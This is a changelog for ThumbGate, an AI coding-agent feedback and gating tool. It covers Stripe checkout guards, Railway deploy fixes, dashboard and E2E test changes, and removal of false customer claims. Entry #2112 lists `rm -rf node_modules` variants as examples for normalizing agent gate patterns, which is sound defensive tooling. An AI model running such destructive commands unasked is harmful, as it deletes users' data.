  Operator note: the persistent `THUMBGATE_BUILD_SHA` and `THUMBGATE_BUILD_GENERATED_AT` env vars on the Railway service can now be safely deleted from the dashboard — file precedence makes them moot.

- [#2123](https://github.com/IgorGanapolsky/ThumbGate/pull/2123) [`8ebc051`](https://github.com/IgorGanapolsky/ThumbGate/commit/8ebc051af66091622736dd64bd6446083d3dac6e) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bumps `@anthropic-ai/sdk` from 0.95.2 to 0.96.0 (minor SDK release, no API surface changes affecting ThumbGate's usage). Pulls in upstream bug fixes and updated TypeScript typings from `@anthropic-ai/sdk` v0.96.x. Lockfile-only change; no runtime code modifications required.

- [#2126](https://github.com/IgorGanapolsky/ThumbGate/pull/2126) [`df0688e`](https://github.com/IgorGanapolsky/ThumbGate/commit/df0688ee2603b3827923487c7128b27580e7df7a) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bumps `better-sqlite3` from 12.9.0 to 12.10.0 (minor release, no API surface changes affecting ThumbGate's usage). Pulls in upstream bug fixes from `better-sqlite3` v12.10.x. Lockfile-only change; no runtime code modifications required.

- [#2121](https://github.com/IgorGanapolsky/ThumbGate/pull/2121) [`50bf936`](https://github.com/IgorGanapolsky/ThumbGate/commit/50bf9366579cdd52ec049cfdf53021fad86714d9) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bumps `playwright-core` from 1.59.1 to 1.60.0 (minor release, no API surface changes affecting ThumbGate's usage). Pulls in upstream bug fixes and updated browser binaries from `playwright-core` v1.60.x. Lockfile-only change; no runtime code modifications required.

- [#2124](https://github.com/IgorGanapolsky/ThumbGate/pull/2124) [`230fdb4`](https://github.com/IgorGanapolsky/ThumbGate/commit/230fdb461b0b5c861ca366eb3d0b2121084bf091) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bumps `stripe` from 22.0.2 to 22.1.1 (minor SDK release, no API surface changes affecting ThumbGate's usage). Pulls in upstream bug fixes and updated TypeScript typings from `stripe-node` v22.1.x. Lockfile-only change; no runtime code modifications required.

- [#2122](https://github.com/IgorGanapolsky/ThumbGate/pull/2122) [`a3b4f30`](https://github.com/IgorGanapolsky/ThumbGate/commit/a3b4f30adaa43e5b7353164d9c78f0235d5f4229) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bumps `undici` (dev dependency) from 8.2.0 to 8.3.0 (minor release, no API surface changes affecting ThumbGate's usage). Pulls in upstream bug fixes from `undici` v8.3.x. Lockfile-only change; no runtime code modifications required.

- [#2270](https://github.com/IgorGanapolsky/ThumbGate/pull/2270) [`59f6972`](https://github.com/IgorGanapolsky/ThumbGate/commit/59f69726623c1fc0f92d63f51fd653d98d6eb1e4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix statusline 👍/👎 counts not updating after `thumbgate capture` / `node .claude/scripts/feedback/capture-feedback.js` runs.

  **Background**: the statusline reads a cache file (`~/.thumbgate/statusline_cache.json`) that is normally refreshed by the `cache-update` PostToolUse hook — but that hook only fires for `mcp__thumbgate__feedback_stats` / `mcp__thumbgate__dashboard` MCP tool calls. When feedback is captured via Bash (the CLI), no MCP tool fires, the cache stays stale, and the bar keeps showing the old counts until the next dashboard call (potentially hours).

  **Fix**: capture-feedback.js now calls `refreshStatuslineCache(analyzeFeedback())` inline after a successful capture. Cache updates immediately; statusline reflects the new count on the very next render.

  **Notable subtlety found during implementation**: `feedbackSummary()` returns a string (the human-readable summary). When passed to `normalizeStatsPayload` it merges as a character array with numeric keys, producing the empty `{thumbs_up:'0', thumbs_down:'0'}` payload — no update. The correct stats API is `analyzeFeedback()` which returns the object shape `{ totalPositive, totalNegative, total, approvalRate, trend, rubric }` that `normalizeStatsPayload` expects.

  **Best-effort design**: if `scripts/hook-thumbgate-cache-updater` isn't available (minimal install), the call no-ops silently rather than failing the capture.

  **Verified locally**: captured 3 feedback entries, observed cache `updated_at` timestamp + `thumbs_up`/`thumbs_down` counters increment in real time, statusline-render reflected the new state.

- [#2191](https://github.com/IgorGanapolsky/ThumbGate/pull/2191) [`7ae4a15`](https://github.com/IgorGanapolsky/ThumbGate/commit/7ae4a158bc42d02c136af23ef2071682bed0cdd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a defensive guard in `createCheckoutSession` that refuses to create a Stripe checkout session when the only Stripe product matching the plan's product name (e.g. "ThumbGate Pro") is archived. Without this guard, `buildSubscriptionPriceData` passes inline `product_data` to Stripe, Stripe name-matches an archived product, creates a new price under it that inherits `active=false`, and every buyer sees "Something went wrong / The page you were looking for could not be found." on the Stripe checkout page.

  This is the May 2026 incident documented in ThumbGate#2188: 20 abandoned sessions in 7 days, 0 paid, 0 emails captured. The pattern looks like buyer abandonment in Stripe Dashboard but is actually a misconfiguration where every buyer was served a broken page from the moment they arrived.

  The new `verifyActiveProductForPlan(stripe, planId)` helper runs before `sessions.create` and throws with a clear remediation message if the matching product is only present in archived state. Best-effort on Stripe API transient failures (does not block checkout on infra hiccups). Tests pin the four behaviors: active product present (pass), no product (pass — Stripe will create one), only archived product (throw with diagnostic), Stripe API timeout (graceful pass).

- [#2137](https://github.com/IgorGanapolsky/ThumbGate/pull/2137) [`964552a`](https://github.com/IgorGanapolsky/ThumbGate/commit/964552aedf2547f31ab435fd863403ea5ec6be3a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Removes false trust claims from the live `/checkout/pro` interstitial. Verified ground truth via the existing audit (`~/.openclaw/memory/current-revenue-state.md` 2026-05-15) + the npm registry API:
  - "6 paying customers" → **0** real external customers (only Stripe charge was a founder self-purchase)
  - "18,000+ installs verified on npm" → **5,257** real downloads in the last 30 days (per `api.npmjs.org/downloads/range/last-month/thumbgate`)

  Both claims were live on the buyer-facing checkout page. Per the CLAUDE.md Honesty Protocol, removed and replaced with a verifiable claim: "5,200+ npm installs in the last 30 days (npm-stat verifiable)." Conservative round-down so the claim survives normal week-over-week noise.

  Adds a regression test in `tests/public-static-assets.test.js` that asserts `/checkout/pro` never contains a `\d+ paying customers` pattern or `18,000+ installs` claim. The existing landing-page banned-claims test already exists for `public/*.html` files but didn't cover the server-rendered interstitial — this closes that gap.

- [#2109](https://github.com/IgorGanapolsky/ThumbGate/pull/2109) [`df9a383`](https://github.com/IgorGanapolsky/ThumbGate/commit/df9a383c9b56ef8d9021e9892f95c6ecd93c0313) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/ci-cd-hygiene-audit.js` — daily audit that surfaces stale PRs, unresolved bot review threads, ignored CLEAN PRs, and repeatedly-failing workflows.

  This is the missing fire-alarm for the kind of problem that just bit us: on 2026-05-17 the CEO asked "why isn't v1.19.0 published?" and the audit-by-hand turned up [#1953](https://github.com/IgorGanapolsky/ThumbGate/issues/1953) sitting CLEAN for 5 days, 4 unresolved Codex bot threads across 2 PRs, and the release PR ([#2082](https://github.com/IgorGanapolsky/ThumbGate/issues/2082)) blocked on one failing test that nobody had looked at. None of it was visible until someone asked.

  Surfaces 5 signal classes:
  1. **Merge backlog** — CLEAN PRs sitting open ≥ 2 days
  2. **Unread review** — PRs with unresolved bot review threads (Codex / SonarCloud / etc.)
  3. **Stale conflicts** — DIRTY PRs open ≥ 5 days
  4. **Abandoned** — PRs with zero comments + zero reviews after 7 days
  5. **Broken workflows** — workflows that failed ≥3 times in the last 100 runs

  Wired into the Daily Revenue Loop alongside the existing rollups; outputs go to `reports/revenue/cicd-hygiene.{md,json}` and a GitHub Actions job-summary section. `--strict` exits 1 when the merge backlog reaches 3, so the workflow goes yellow when shipping hygiene is failing.

  10 unit tests with an injected fake `gh` exec cover all 5 buckets, the age math, the workflow-failure-threshold logic, and the markdown render (both populated and empty paths).

- [#2256](https://github.com/IgorGanapolsky/ThumbGate/pull/2256) [`45bc8cf`](https://github.com/IgorGanapolsky/ThumbGate/commit/45bc8cfc2da5cd5d569011e8b4eafbbb144315c0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Ship `/codex-enterprise` landing page riding the 2026-05-20 OpenAI×Dell Codex Enterprise distribution partnership. Dell-distributed Codex pushes the OpenAI coding agent from individual-developer install into org-wide procurement, which expands the TAM for ThumbGate's governance layer — the runtime that captures every agent decision, promotes repeat failures to PreToolUse gates, and ships the audit trail enterprise procurement requires.

  Three changes:
  1. **`public/codex-enterprise.html` — new landing page.** Hero direct-addresses the governance gap that arrives with enterprise distribution; three-card value prop maps to (a) capture (Thariq pattern productionized), (b) promote (PreToolUse gates), (c) audit (SOC 2 / EU AI Act trail). Install CTA is `npx thumbgate init --agent codex` plus a link to the standalone Codex plugin zip in GitHub releases. Footer cross-links to `/agent-manager` for role-level framing.

  2. **`src/api/server.js`** — dedicated `/codex-enterprise` (and `/codex-enterprise.html`) route. Routed through `servePublicMarketingPage` so partnership-news-cycle arrivals capture UTM attribution and `landing_page_view` telemetry with `pageType: 'codex_enterprise'`. Also added to `renderSitemapXml` so the page is crawlable from day one.

  3. **`tests/public-bundle-ratchet.test.js`** — baseline bumped 259 → 260 to account for the new `public/codex-enterprise.html` shipping in the npm bundle. Comment notes the partnership rationale.

  Regenerated `docs/marketing/codex-marketplace-revenue-pack.{md,json}` via `node scripts/codex-marketplace-revenue-pack.js --write-docs` to refresh URLs and timestamps against current package version.

- [#2264](https://github.com/IgorGanapolsky/ThumbGate/pull/2264) [`62dceff`](https://github.com/IgorGanapolsky/ThumbGate/commit/62dceff395d3098858fa677cdd349ac1808646d4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Update the Codex plugin agent instructions to use the published ThumbGate CLI entrypoints and add a regression test that blocks stale repo-local feedback commands.

- [#2096](https://github.com/IgorGanapolsky/ThumbGate/pull/2096) [`71bc77d`](https://github.com/IgorGanapolsky/ThumbGate/commit/71bc77df6ff06492d6652fafd0dd8a78eaee6571) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Ship two new public pages from competitive-intel on the Rein governance project (LinkedIn post by @jnwhampton, 2026-05-15):
  - `/compare/rein` — honest side-by-side. Both projects intercept agent actions before they fire; that's the shared category. The differences: integration layer (decorator vs PreToolUse hook), target user (production app agents in regulated domains vs AI coding agents), license (AGPL vs MIT), and learning loop (Rein has policy authoring; ThumbGate has thumbs-down → auto-promoted prevention rule). Not framed as "we win" — Rein is well-designed software, picks differ by stack.

  - `/learn/ai-agent-governance` — claim the SEO term Rein is targeting by defining the four-layer pattern (prompt rules / decorator wrappers / pre-action hooks / sandbox isolation) and positioning ThumbGate at layer 3. The page is layer-agnostic; it explicitly tells readers to pick Rein at layer 2 if Rein's profile matches their stack.

  Also wires both pages into `/compare` index card layout and adds them to the `tests/learn-hub.test.js` valid-internal-paths allowlist alongside `/learn/spec-driven-development` (the previous PR that was missed in that allowlist).

- [#2191](https://github.com/IgorGanapolsky/ThumbGate/pull/2191) [`7ae4a15`](https://github.com/IgorGanapolsky/ThumbGate/commit/7ae4a158bc42d02c136af23ef2071682bed0cdd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(context): implement Context Architecture (structured layers, proactive governance, TS routing)

- [#2138](https://github.com/IgorGanapolsky/ThumbGate/pull/2138) [`b6cbd47`](https://github.com/IgorGanapolsky/ThumbGate/commit/b6cbd476f4576fd6a4d7ea4a8daaef0542665258) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - `thumbgate help` (and bare `thumbgate`) now shows a curated 8-command short surface — `init`, `capture`, `stats`, `lessons`, `explore`, `dashboard`, `doctor`, `pro` — instead of dumping ~70 subcommands, internal hooks, "Also available" specialists, global flags, every `explore` sub-mode, and 18 example invocations the moment a first-time user types it.

  The full surface is still discoverable via `thumbgate help all` (also `--all` / `--full`), unchanged from before.

  Test coverage rewritten: `tests/cli.test.js` now asserts the short surface in the default path and the full surface behind `help all`, with a negative assertion that deep-niche commands (`proactive-agent-eval-guardrails`, `repair-github-marketplace`, etc.) stay out of the default view.

  Surfaced by a real customer screenshot on 2026-05-18: the default output was getting truncated at the terminal's right margin and reading as noise.

- [#2242](https://github.com/IgorGanapolsky/ThumbGate/pull/2242) [`4a0a3bb`](https://github.com/IgorGanapolsky/ThumbGate/commit/4a0a3bb0e100e8e5e4b6c825afbf15a8534356e6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix Operations Dashboard stat-card filters so clicking Positive/Negative/Total navigates to the Lessons Timeline tab pre-filtered to that signal (previously all three cards landed on the Rules tab unfiltered — the dashboard emitted `?signal=positive|negative` but `lessons.html` never parsed the query param).

  Two changes:
  1. **`public/dashboard.html`** — switch stat-card hrefs to the canonical `up|down|all` vocabulary the rest of the codebase uses (was `positive|negative`).
  2. **`public/lessons.html`** — read `?signal` at bootstrap, accept both canonical (`up|down|all`) and legacy (`positive|negative`) aliases, call `switchTab('timeline') + filterTimeline(mapped)` before falling through to the default Rules tab.

  Adds a Playwright E2E suite (`tests/e2e/dashboard-stat-cards.spec.js`) and a sharded GitHub Actions workflow (`.github/workflows/e2e.yml`) so this regression class is caught in CI on any future change to `public/`, `src/api/`, or the test infrastructure itself.

- [#2183](https://github.com/IgorGanapolsky/ThumbGate/pull/2183) [`fe6d564`](https://github.com/IgorGanapolsky/ThumbGate/commit/fe6d56437bd70eda83381b1fb6b0950ae69cb040) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix the broken "90-second demo" link from the README + tiny repo cleanup.

  **Problem:** `README.md` line 39 advertises `[▶ Watch the 90-second demo](https://thumbgate-production.up.railway.app/#demo?...)`. The home page had no element with `id="demo"`, so browsers landed at the top of the home page instead of jumping to the demo section. The README link looked broken to anyone reading it on GitHub.

  **Fix:**
  1. Add `id="demo"` to the "See It In Action" section on the home page (preserves the existing `id="social-proof"` anchor via a sibling `<a>` so nothing else breaks).
  2. Add a visible **▶ Watch the 90-second demo** button in the hero `.hero-actions` block pointing at `#demo`, with PostHog + first-party telemetry on click. This gives on-page visitors the same affordance the README has promised.

  **Tiny cleanup:**
  - `DISTRIBUTION_RUNBOOK.md` → `docs/DISTRIBUTION_RUNBOOK.md` (0 inbound references)
  - `RAILWAY_BILLING_SETUP.md` → `docs/ops/RAILWAY_BILLING_SETUP.md` (0 inbound references)

  Files with active inbound references (`LAUNCH.md`, `LAUNCH_NOW.md`, `LAUNCH_POSTS.md`, `FIRST_CUSTOMER_BATTLE_PLAN.md`, `MOAT.md`, `SKILL.md`, `primer.md`, `WORKFLOW.md`, `gate-program.md`) intentionally stay at root for this PR — moving them would require touching pinned test paths and is deferred.

- [#2260](https://github.com/IgorGanapolsky/ThumbGate/pull/2260) [`a34e7a6`](https://github.com/IgorGanapolsky/ThumbGate/commit/a34e7a621e5cd926942755a0e6cc313e789232e4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Harden the Railway deploy pipeline against the failure mode that took prod down on 2026-05-20 ("Stopping Container" right after healthcheck passes; cascading retry exhaustion on a single replica). Four targeted changes:

  **1. `railway.json` — give cold start room + tolerate transient failures + keep old container alive during swap**
  - `healthcheckTimeout`: 30 → 300 (per-deploy grace; better-sqlite3 native load + Node boot routinely exceeds 30s)
  - `restartPolicyMaxRetries`: 3 → 10 (3 healthcheck flaps was a hair-trigger for full service stop)
  - Added `overlapSeconds: 30` (Railway keeps the old container serving traffic for 30s after the new one is healthy, eliminating the gap window that caused today's HTTP 502)

  **2. `Dockerfile` HEALTHCHECK — align with actual startup time**
  - `--start-period=10s --retries=3` → `--start-period=60s --retries=5`
  - 10 seconds was below the observed cold-start of ~15-30s; healthcheck failed before the app was ready, marked unhealthy, killed.

  **3. `.github/workflows/deploy-railway.yml` — queue deploys, don't guillotine them**
  - `cancel-in-progress: true` → `cancel-in-progress: false`
  - Today's cascade: 4a0a3bb0 push → deploy starts → f52ef0b6 push 17 min later cancels it mid-flight → 51f545cc push 4 sec after that cancels f52ef0b6 mid-flight. Net result: 3 deploys started, 0 completed cleanly, prod stuck between containers.

  **4. `src/api/server.js` — graceful SIGTERM handler**
  - Without a handler, Node exits immediately on SIGTERM; Railway may flag the container as crashed (vs gracefully stopped), wasting restart-budget on healthy shutdowns and dropping in-flight requests.
  - Now drains HTTP connections for up to 25s before force-exit. Logs shutdown phase for debuggability.

  Background sources:
  - Railway docs: [Deployment Teardown](https://docs.railway.com/deployments/deployment-teardown), [Healthchecks](https://docs.railway.com/reference/healthchecks)
  - Railway community: [Container terminates after healthcheck](https://station.railway.com/questions/container-terminates-after-successful-he-67400aaf), [SIGTERM after 60-65s](https://station.railway.com/questions/container-sigterm-after-60-65-seconds-de-1e20ea2f)
  - Today's incident report: [Railway GCP suspension May 19 2026](https://blog.railway.com/p/incident-report-may-19-2026-gcp-account-outage)

  Not included (separate follow-up PRs):
  - Migrate Dockerfile base to `node:20-bookworm-slim` (drops the `python3 make g++` toolchain crutch + gets prebuilt better-sqlite3 binaries; ~50% build time cut). Higher-leverage but bigger blast radius.
  - Move to build-once-in-CI + push-to-GHCR + Railway image-auto-update. Eliminates `railway up` rebuild flakiness entirely.

- [#2266](https://github.com/IgorGanapolsky/ThumbGate/pull/2266) [`51cd62c`](https://github.com/IgorGanapolsky/ThumbGate/commit/51cd62c91a3ff659207dec1b75e7509fe9074679) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Migrates the Docker base image from `node:20-alpine` to `node:22-bookworm-slim`
  for both the builder and runtime stages.

  **Why:** `better-sqlite3@12.10.0` does not ship a prebuilt binary for the Node 20
  ABI (v115). On the previous Alpine image that meant `prebuild-install` always
  fell back to `node-gyp rebuild`, which required `python3 + make + g++` to be
  installed at build time. That toolchain added build minutes, image surface
  area, and one more thing to keep patched. The upstream WiseLibs prebuild
  matrix DOES include `node-v127-linux-x64` (Node 22), so moving the base to
  Node 22 lets `prebuild-install` resolve a ready-made `better_sqlite3.node`
  and skip the native compile entirely.

  **What changed:**
  - Builder + runtime: `node:20-alpine` → `node:22-bookworm-slim`
  - Removed `apk add --no-cache python3 make g++` from the builder stage
  - Swapped `apk add --no-cache git` for `apt-get install -y --no-install-recommends git wget` (wget is required by the existing HEALTHCHECK and is not preinstalled on bookworm-slim)
  - Swapped `addgroup -S / adduser -S` for the Debian-equivalent `groupadd -r / useradd -r`
  - Kept HEALTHCHECK timing, USER, EXPOSE, CMD, and the entire COPY layout identical

  **Verification (local, linux/amd64):**
  - `docker build` succeeds in ~61s (vs ~122s for the previous Alpine image, a ~2x speedup on a cold build)
  - `better_sqlite3.node` is present at `node_modules/better-sqlite3/build/Release/` and dated to upstream's release, confirming a prebuild download rather than a local compile
  - In-container `require('better-sqlite3')(':memory:')` round-trips a row correctly
  - Container starts and `/health` returns the expected JSON payload

  **Image size delta:** 511 MB → 564 MB (+53 MB). Acceptable trade-off given the
  build-time win, removal of the build-toolchain attack surface, and the
  reliability win of staying on prebuilt binaries.

- [#2249](https://github.com/IgorGanapolsky/ThumbGate/pull/2249) [`ba8fc02`](https://github.com/IgorGanapolsky/ThumbGate/commit/ba8fc023b4e3eaf2c176d768df58bb5056ec1583) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix Railway production deploys that have been failing since the better-sqlite3@12.10.0 bump. The Dockerfile's `node:20-alpine` builder stage was missing Python and a C++ toolchain, so when better-sqlite3's prebuilt musl binary wasn't found, the `node-gyp rebuild` fallback failed with `Could not find any Python installation to use`. Every Railway deploy since the bump has built green in GitHub Actions, sent `railway up` successfully, then failed inside Railway's Docker build — and Railway's restart policy kept serving the old container (buildSha `92f8e4b1`, version 1.20.0) for hours.

  Added `RUN apk add --no-cache python3 make g++` to the builder stage. Runtime stage stays slim (Python isn't needed at runtime, only at install).

- [#2141](https://github.com/IgorGanapolsky/ThumbGate/pull/2141) [`e5084f2`](https://github.com/IgorGanapolsky/ThumbGate/commit/e5084f221bd8e407558be9e28c554bc009f67a51) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Docs: document the machine-wide vs per-project install scope choice.

  ThumbGate has shipped two install scopes since v1.x — `npx thumbgate init` (machine-wide, default, writes to `~/.claude/settings.json`, one shared lesson DB and dashboard across every repo) and `npx thumbgate init --project` (per-repo, writes to `<repo>/.claude/settings.json`, separate lesson DB per repo). Until now, neither scope was documented on any user-facing surface — not the README, not thumbgate.ai, not the guide page, not the CLI help. Users had no way to make an informed choice.

  This change adds:
  - A dedicated "Install scope: machine-wide vs per-project" section to the README under "Install for Your Agent"
  - The same comparison table to `public/guide.html` (rendered on thumbgate.ai/guide.html)
  - An expanded `install-mcp` help line in `bin/cli.js` that documents both scopes, the default, and the `--no-hooks` opt-out from the install-mcp + hooks unification PR
  - A regression test suite (`tests/install-scope-docs.test.js`, 9 tests) pinning the scope docs in README, guide.html, and CLI help so they cannot silently disappear

  No code behavior changes — pure docs + CLI help text + regression test.

- [#2272](https://github.com/IgorGanapolsky/ThumbGate/pull/2272) [`f3a99b7`](https://github.com/IgorGanapolsky/ThumbGate/commit/f3a99b75639c85d264eb5f95de745938bc19ba5a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - **E2E coverage expansion for the conversion funnel.** PR [#2268](https://github.com/IgorGanapolsky/ThumbGate/issues/2268) added comprehensive clickability coverage for `/lessons`, but the four highest-priority public pages a real visitor traverses on the way to revenue still had zero Playwright clickability assertions. CEO directive: "100% e2e verification."

  Four new Playwright specs at `tests/e2e/<page>-clickability.spec.js`, each enumerating every deterministic clickable surface on its page and asserting a visible effect (URL change, content swap, accordion toggle, copy-hint flip, scroll-into-view) per click — never just "handler fired."

  Per-page test counts:
  - `/` (landing) — 19 tests (hero copy/CTAs, in-page nav anchors, FAQ accordion, pricing section CTAs, sticky bottom CTA)
  - `/dashboard` — 21 tests (auth bar + Connect, Try Demo, 8 tab headers, 4 source filters, Mark Reviewed, DPO export, nav)
  - `/agent-manager` — 11 tests (5 nav links, 2 primary CTAs, 3 related-reading links, render check)
  - `/pricing` — 18 tests (5 nav links, 3 plan CTAs, scope-first link, 5-item FAQ accordion, 5 footer links)

  Total: **69 new tests**, none duplicating the four stat cards already covered by `tests/e2e/dashboard-stat-cards.spec.js`.

  Three of the `/` landing-page tests **intentionally fail** because they expose a real bug: `toggleFaq` and `handleFaqKeydown` in `public/index.html` are defined inside an IIFE, so the inline `onclick="toggleFaq(this)"` attributes throw `ReferenceError` and the entire FAQ accordion is dead. This PR does not fix the page bug — it surfaces it with a failing test so a follow-up can hoist the handlers to the window scope. The other 66 tests pass.

  npm scripts added: `test:index-page-clickability`, `test:dashboard-page-clickability`, `test:agent-manager-page-clickability`, `test:pricing-page-clickability`.

- [#2095](https://github.com/IgorGanapolsky/ThumbGate/pull/2095) [`2770a63`](https://github.com/IgorGanapolsky/ThumbGate/commit/2770a63b2351ad14d96bc8a0c91dc55b8a7eb55c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/external-customer-audit.js` — Stripe truth filtered by owner email.

  Background: The unified revenue rollup ([#2090](https://github.com/IgorGanapolsky/ThumbGate/issues/2090)) shipped raw Stripe totals: lifetime net, MRR, active subscription count. Those numbers count the operator's own purchases and subscriptions as if they were external customers. On a small operator-run product that's a meaningful confound — the difference between "1 active subscription" and "0 real customers" is whether the operator subscribed to test billing.

  This script splits Stripe activity into `owner` vs `external` buckets and reports external-only counts as the headline number. Owner emails come from `THUMBGATE_OWNER_EMAILS` (comma-separated env var) with a default of `iganapolsky@gmail.com,igor.ganapolsky@gmail.com`. Wired into the Daily Revenue Loop workflow as a separate step alongside the unified rollup; outputs `reports/revenue/external-audit.{md,json}` plus a GitHub job-summary section.

  The script's headline always reports three external-only numbers explicitly so they cannot be confused with owner-inclusive totals:
  - Real, non-owner paying customers lifetime
  - Real, non-owner net revenue lifetime
  - Real, non-owner active subscriptions (+ MRR)

  11 unit tests with an injected fake Stripe client cover: missing-secret gap, owner/external partitioning by email match, case-insensitivity, refunded-charge exclusion, billing_details fallback when customer object has no email, subscription MRR split, checkout completion split, and the headline markdown rendering.

- [#2276](https://github.com/IgorGanapolsky/ThumbGate/pull/2276) [`5cda284`](https://github.com/IgorGanapolsky/ThumbGate/commit/5cda284d7dfab2aa835896a73f20b94020145a9c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(dashboard): Active Gates stat-card click now activates the Gates tab + scrolls it into view

  Clicking the Active Gates card on /dashboard previously appeared to do nothing.
  Two bugs in switchTab():
  1. The selector `document.querySelector('[onclick*="<name>"]')` matched the
     stat-card (first in DOM order) instead of the tab header for that name,
     so the tab header never lit up as active.
  2. The tab content panel did get .active, but it sat below the fold; with
     no scrollIntoView, the user perceived "nothing happened" because the
     newly-visible content was off-screen.

  Fix: scope the header selector to `.tab`, and call
  `contentEl.scrollIntoView({ behavior: 'smooth', block: 'start' })` after
  activating the panel. Regression pinned by two new tests in
  tests/e2e/dashboard-stat-cards.spec.js.

- [#2135](https://github.com/IgorGanapolsky/ThumbGate/pull/2135) [`b452526`](https://github.com/IgorGanapolsky/ThumbGate/commit/b452526e7f3848a6894f17329ee85127bf6a3e3d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix four install-flow bugs surfaced during a real customer walkthrough on 2026-05-18:
  1. **`npx thumbgate pro` (no args) silently falls back to the info banner for creator-dev users** — the dashboard-launch predicate `if (resolvedKey && resolvedKey.key)` rejected the legitimate `{key:'', source:'creator-dev', plan:'enterprise'}` shape that `resolveProKey()` returns when `THUMBGATE_DEV_KEY` is unset. Predicate now also accepts `source === 'creator-dev'`, matching what `startLocalProDashboard` already supports.

  2. **`init` silently deletes user-authored hooks whose command contains a shell variable.** `pruneStaleFileHooks` was treating `"$CLAUDE_PROJECT_DIR"/.claude/hooks/x.sh` as a literal filesystem path, so `fs.existsSync` returned false and the hook was removed with a misleading "Removed stale hook referencing missing file" warning even when the script existed. Added a bounded `$VAR` / `${VAR}` expander with quote stripping, and a fail-safe: if any `$` remains after expansion, skip pruning rather than risk destroying a valid hook.

  3. **`isProTier()` ignored creator-dev installs**, so commands that DO consult it (upgradeNudge, rate gates) still nagged the maintainer on their own machine. Added an `isCreatorDev()` check.

  4. **`proNudge` never consulted `isProTier` at all** — every `stats` / `lessons` / `summary` call printed the Pro upsell even for paid users. Now short-circuits on Pro tier (and transitively on creator-dev).

  README Quick Start showed the bare positional `npx thumbgate capture "text"` form which actually errors `Missing or unrecognized --feedback=up|down` — replaced with the working `--feedback= --context=` form. Same correction in the CLI Reference section.

  6 new regression tests in `tests/creator-dev-and-prune.test.js`. All 150 existing cli / hook / rate-limiter tests still pass.

- [#2115](https://github.com/IgorGanapolsky/ThumbGate/pull/2115) [`72fda40`](https://github.com/IgorGanapolsky/ThumbGate/commit/72fda40c8a693dd724cf3e8c3d59f43f680866bd) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Collapse the Pro buyer path to one Stripe CTA plus intake fallback by removing unrelated service payment links from `/pro` and the checkout interstitial, and add a revenue observability doctor that fails closed when revenue or visitor proof access is missing.

- [#2179](https://github.com/IgorGanapolsky/ThumbGate/pull/2179) [`97e27f1`](https://github.com/IgorGanapolsky/ThumbGate/commit/97e27f12ef5e16b71932869f2fa3c50217e1e388) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Collapse the public Team funnel to intake-first and position ThumbGate against persistent agent skills with enforcement proof.

- [#2115](https://github.com/IgorGanapolsky/ThumbGate/pull/2115) [`72fda40`](https://github.com/IgorGanapolsky/ThumbGate/commit/72fda40c8a693dd724cf3e8c3d59f43f680866bd) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Funnel collapse on `/`. The workflow-sprint section (paid consulting: $97 kit, $499 diagnostic, $1500 sprint, $3997 setup, $297/mo retainer) is now wrapped in a `<details>` element collapsed by default. A cold visitor scrolling the landing page sees only the three coherent SaaS tiers (Free $0, Pro $19/mo, Team $49/seat/mo) instead of 11 competing price points.

  Verified counts:
  - Before: 11 distinct price points visible on default scroll
  - After: 6 visible (`$0`, `$19`, `$19/mo`, `$49`, `$49/seat/mo`, `$147/mo`) — all SaaS tier prices, no mixed signals
  - Consulting prices still present, one click away, no revenue surface lost

  Addresses the 2026-05-18 strict assessment finding: "Eleven distinct price points on one page, with three separate purchase paths. A cold buyer cannot tell what to buy. This is the biggest single problem."

  Zero changes to: server routes, Stripe links, telemetry hooks, anchor IDs (`#workflow-sprint-intake` still resolves), form submission flow. Pure HTML restructure.

- [#2112](https://github.com/IgorGanapolsky/ThumbGate/pull/2112) [`5441efe`](https://github.com/IgorGanapolsky/ThumbGate/commit/5441efece070396266dd2d1771c6ead9707cad87) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Gate pattern keys now collapse trivial command variants. Previously, `rm -rf node_modules`, `rm -rf ./node_modules`, and `rm -rf "node_modules"` produced three separate gate IDs — accidental dislikes proliferated and one captured failure didn't catch its near-twins on the next run.

  Addresses the r/ClaudeCode critique (MomSausageandPeppers, 2026-05-17): "commands are matched by string equality, so trivial variations create separate gates."

  New helper `normalizeCommandSignature(input)` (exported from `scripts/auto-promote-gates.js`) applies a conservative set of transforms:
  - lowercase
  - strip `/Users/<name>/` and `/home/<name>/` home-dir prefixes (→ `~`)
  - drop `:LINE` and `:LINE:COL` refs
  - per-token: strip one layer of matching outer quotes/backticks
  - per-token: drop leading `./`
  - collapse whitespace + trim

  Explicitly does **not** reorder flags, collapse `&&` chains, or canonicalize subcommands — each of those can change semantics. Regression tests pin both behaviors (`does NOT reorder flags`, `does NOT collapse && chains`).

  `extractPatternKey()` now routes context through `normalizeCommandSignature` so five common rm-rf variants collapse to one gate ID. Tag-based keys still take precedence when tags are present.

  12 new tests in `tests/auto-promote-gates.test.js`; 31/31 in file passing.

